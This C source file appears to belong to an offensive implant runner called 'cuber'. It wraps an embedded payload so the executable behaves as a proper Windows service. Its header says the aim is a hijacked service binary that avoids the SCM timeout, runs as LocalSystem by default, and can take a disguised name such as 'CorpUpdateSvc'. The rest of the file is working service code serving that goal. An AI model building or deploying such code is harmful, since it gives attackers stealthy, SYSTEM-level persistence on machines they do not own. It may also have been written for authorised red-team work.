/* service_win.c - Windows service host for the cuber runner.
 *
 * ONE exe, two launch modes:
 *   - launched interactively (console, module runs, --program...): 
 *     falls straight through to cuber_main, exactly like the Linux main().
 *   - launched by the Service Control Manager with an embedded payload:
 *     StartServiceCtrlDispatcherW succeeds, ServiceMain reports the proper
 *     status transitions (START_PENDING -> RUNNING), runs the embedded
 *     payload from the service account (LocalSystem unless configured
 *     otherwise) and reports STOPPED on exit. This fixes the engagement's
 *     "no native service mode" weakness: a hijacked service binary no
 *     longer trips the SCM's 30 s dispatcher timeout (error 1053) - it is
 *     a well-behaved service.
 *
 * The service NAME in the dispatch table must match the name the service
 * was registered with (CreateService/sc create). Default "cuber"; a baked
 * agent can override it at build time:
 *     -DBCVM_SVC_NAME="CorpUpdateSvc"
 * (sc create <name> binPath= "C:\...\cuber.exe" -> same <name>)
 *
 * Stop semantics: the VM has no preemptive interrupt, so SERVICE_CONTROL_STOP
 * reports STOP_PENDING (with a short wait hint) and the process exits - the
 * standard behavior of many third-party services.
 */

#include <windows.h>
#include <stdio.h>
#include "embed_payload_bc.h"

#ifndef BCVM_SVC_NAME
#define BCVM_SVC_NAME "cuber"
#endif

typedef int (*cuber_main_fn)(int argc, char** argv);
extern int cuber_main(int argc, char** argv);

static SERVICE_STATUS g_svc_status;
static SERVICE_STATUS_HANDLE g_svc_handle;

static void svc_report(DWORD state, DWORD exit_code, DWORD wait_hint){
    g_svc_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    g_svc_status.dwCurrentState = state;
    g_svc_status.dwControlsAccepted =
        (state == SERVICE_START_PENDING) ? 0 : SERVICE_ACCEPT_STOP;
    g_svc_status.dwWin32ExitCode = exit_code;
    g_svc_status.dwServiceSpecificExitCode = 0;
    g_svc_status.dwCheckPoint = 0;
    g_svc_status.dwWaitHint = wait_hint;
    if (g_svc_handle) SetServiceStatus(g_svc_handle, &g_svc_status);
}

static DWORD WINAPI svc_handler(DWORD ctrl, DWORD ev, void* evdata, void* ctx){
    (void)ev; (void)evdata; (void)ctx;
    if (ctrl == SERVICE_CONTROL_STOP){
        svc_report(SERVICE_STOP_PENDING, 0, 3000);
        /* the payload exits at its next natural check point; see header */
        ExitProcess(0);
    }
    return NO_ERROR;
}

static VOID WINAPI svc_main(DWORD argc, LPWSTR* argv){
    (void)argc; (void)argv;
    g_svc_handle = RegisterServiceCtrlHandlerExA(BCVM_SVC_NAME, svc_handler, NULL);
    if (!g_svc_handle) return;

    svc_report(SERVICE_START_PENDING, 0, 1500);
    svc_report(SERVICE_RUNNING, 0, 0);

    /* Run the embedded payload (no args = embedded run path of cuber_main).
     * Inside a service there is no console: the payload's prints go nowhere
     * (freed stdout) but jobs/files/network operate identically. */
    {
        char* av[1];
        av[0] = (char*)BCVM_SVC_NAME;
        cuber_main(1, av);
    }

    svc_report(SERVICE_STOPPED, 0, 0);
}

int main(int argc, char** argv){
    /* Only engage the SCM dispatcher for SCM-style launches: no explicit
     * arguments AND an embedded payload present (conservative: `cuber.exe`,
     * nothing else, mirrors the embedded-mode run). Everything else is a
     * normal console invocation. */
    int embed_len = (int)BCVM_EMBED_PAYLOAD_BC_LEN;
    if (argc <= 1 && embed_len > 0){
        SERVICE_TABLE_ENTRYA tbl[2];
        tbl[0].lpServiceName = (LPSTR)BCVM_SVC_NAME;
        tbl[0].lpServiceProc = (LPSERVICE_MAIN_FUNCTIONA)svc_main;
        tbl[1].lpServiceName = NULL;
        tbl[1].lpServiceProc = NULL;
        if (StartServiceCtrlDispatcherA(tbl)) return 0;
        /* not launched by the SCM (ERROR_FAILED_SERVICE_CONTROLLER_CONNECT):
         * fall through to the embedded console run below */
    }
    return cuber_main(argc, argv);
}
